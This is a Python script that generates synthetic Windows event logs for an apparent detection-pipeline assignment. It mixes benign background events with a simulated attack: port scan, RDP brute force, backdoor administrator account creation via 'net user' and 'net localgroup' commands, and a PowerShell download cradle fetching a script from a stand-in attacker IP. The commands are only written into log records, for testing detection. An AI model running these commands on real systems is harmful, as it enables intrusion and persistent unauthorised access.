"""Fake-attack log generator.

Produces a JSONL file of synthetic Windows events: a stream of normal
background activity with the holiday-weekend attack story injected partway
through. Each line is a raw Windows-style record:

    {"event_id": 4625, "timestamp": "...Z", "host": "WIN-VM",
     "fields": {"TargetUserName": "admin", "IpAddress": "10.0.0.66", ...}}

The replay tool reads this file and feeds it through the pipeline as if the
events were arriving live. Run directly:

    python -m tools.generate_logs --out data/sample_attack.jsonl
"""

from __future__ import annotations

import argparse
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

# Attack parameters (match the assignment scenario).
ATTACKER_IP = "10.0.0.66"          # the Kali box
VICTIM_HOST = "WIN-VM"
ADMIN_USER = "sysadmin"
NEW_BACKDOOR_USER = "svc_update"

NORMAL_USERS = ["alice", "bob", "carol", "dave", "sysadmin"]
NORMAL_IPS = ["192.168.56.10", "192.168.56.11", "192.168.56.12", "-"]
COMMON_PROCESSES = [
    r"C:\Windows\System32\svchost.exe",
    r"C:\Windows\System32\notepad.exe",
    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    r"C:\Windows\explorer.exe",
]


def _rec(event_id: int, ts: datetime, fields: dict[str, Any], host: str = VICTIM_HOST) -> dict:
    return {
        "event_id": event_id,
        "timestamp": ts.astimezone(timezone.utc).isoformat(),
        "host": host,
        "fields": fields,
    }


def generate_background(start: datetime, count: int, rng: random.Random) -> list[dict]:
    """Routine, benign events spread over time."""
    events: list[dict] = []
    t = start
    for _ in range(count):
        t = t + timedelta(seconds=rng.randint(5, 90))
        roll = rng.random()
        user = rng.choice(NORMAL_USERS)
        ip = rng.choice(NORMAL_IPS)
        if roll < 0.45:
            # successful interactive/network logon
            events.append(_rec(4624, t, {
                "TargetUserName": user,
                "IpAddress": ip,
                "LogonType": rng.choice(["2", "3", "10"]),
                "SubjectUserName": "-",
            }))
        elif roll < 0.6:
            # logoff
            events.append(_rec(4634, t, {"TargetUserName": user, "LogonType": "3"}))
        elif roll < 0.75:
            # process creation
            events.append(_rec(4688, t, {
                "SubjectUserName": user,
                "NewProcessName": rng.choice(COMMON_PROCESSES),
                "CommandLine": rng.choice(COMMON_PROCESSES),
            }))
        elif roll < 0.85:
            # occasional single failed logon (fat-fingered password)
            events.append(_rec(4625, t, {
                "TargetUserName": user,
                "IpAddress": ip,
                "LogonType": "2",
                "Status": "0xC000006A",
            }))
        else:
            # special privileges on legit admin logon
            events.append(_rec(4672, t, {"TargetUserName": user}))
    return events


def generate_attack(start: datetime, rng: random.Random) -> list[dict]:
    """The injected attack chain: recon -> brute force -> success -> priv-esc."""
    events: list[dict] = []
    t = start

    # 1) Recon: a burst of inbound network connections (port scan) via Sysmon.
    for port in [135, 139, 445, 3389, 22, 80, 443, 5985]:
        t = t + timedelta(milliseconds=rng.randint(80, 400))
        events.append(_rec(3, t, {
            "SourceIp": ATTACKER_IP,
            "DestinationIp": "192.168.56.20",
            "DestinationPort": str(port),
            "Image": "System",
        }))

    # 2) Brute force: many failed RDP logons from the attacker IP.
    t = t + timedelta(seconds=20)
    for _ in range(35):
        t = t + timedelta(seconds=rng.randint(2, 6))
        events.append(_rec(4625, t, {
            "TargetUserName": ADMIN_USER,
            "IpAddress": ATTACKER_IP,
            "LogonType": "10",
            "Status": "0xC000006A",     # bad password
            "WorkstationName": "KALI",
        }))

    # 3) Success: the guess lands.
    t = t + timedelta(seconds=rng.randint(3, 8))
    events.append(_rec(4624, t, {
        "TargetUserName": ADMIN_USER,
        "IpAddress": ATTACKER_IP,
        "LogonType": "10",
        "SubjectUserName": "-",
        "WorkstationName": "KALI",
    }))
    # special privileges assigned to the session
    t = t + timedelta(seconds=1)
    events.append(_rec(4672, t, {"TargetUserName": ADMIN_USER}))

    # 4) Privilege escalation / persistence: create a user, add to Administrators.
    t = t + timedelta(seconds=rng.randint(5, 15))
    events.append(_rec(4688, t, {
        "SubjectUserName": ADMIN_USER,
        "NewProcessName": r"C:\Windows\System32\net.exe",
        "CommandLine": f"net user {NEW_BACKDOOR_USER} P@ssw0rd123 /add",
    }))
    t = t + timedelta(seconds=2)
    events.append(_rec(4720, t, {
        "TargetUserName": NEW_BACKDOOR_USER,
        "SubjectUserName": ADMIN_USER,
    }))
    t = t + timedelta(seconds=3)
    events.append(_rec(4688, t, {
        "SubjectUserName": ADMIN_USER,
        "NewProcessName": r"C:\Windows\System32\net.exe",
        "CommandLine": f"net localgroup Administrators {NEW_BACKDOOR_USER} /add",
    }))
    t = t + timedelta(seconds=1)
    events.append(_rec(4732, t, {
        "TargetUserName": NEW_BACKDOOR_USER,
        "GroupName": "Administrators",
        "SubjectUserName": ADMIN_USER,
    }))
    # a suspicious PowerShell download cradle for good measure
    t = t + timedelta(seconds=4)
    events.append(_rec(4104, t, {
        "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.66/x.ps1')",
        "SubjectUserName": ADMIN_USER,
    }))
    return events


def build(count_background: int, seed: int, attack_offset_min: int) -> list[dict]:
    rng = random.Random(seed)
    # Start the timeline a couple of hours ago so timestamps look recent.
    start = datetime.now(timezone.utc) - timedelta(hours=2)

    events = generate_background(start, count_background, rng)
    attack_start = start + timedelta(minutes=attack_offset_min)
    events += generate_attack(attack_start, rng)
    # Some trailing background noise after the attack.
    events += generate_background(attack_start + timedelta(minutes=5), count_background // 4, rng)

    events.sort(key=lambda e: e["timestamp"])
    return events


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate a synthetic attack log file.")
    parser.add_argument("--out", default="data/sample_attack.jsonl", help="Output JSONL path")
    parser.add_argument("--background", type=int, default=400, help="Number of background events")
    parser.add_argument("--seed", type=int, default=1337, help="Random seed for reproducibility")
    parser.add_argument("--attack-offset", type=int, default=30, help="Minutes into timeline before attack starts")
    args = parser.parse_args()

    events = build(args.background, args.seed, args.attack_offset)

    out_path = Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    with open(out_path, "w", encoding="utf-8") as fh:
        for ev in events:
            fh.write(json.dumps(ev) + "\n")

    print(f"Wrote {len(events)} events to {out_path}")
    print(f"Attack IP: {ATTACKER_IP}  Target user: {ADMIN_USER}  Backdoor user: {NEW_BACKDOOR_USER}")


if __name__ == "__main__":
    main()
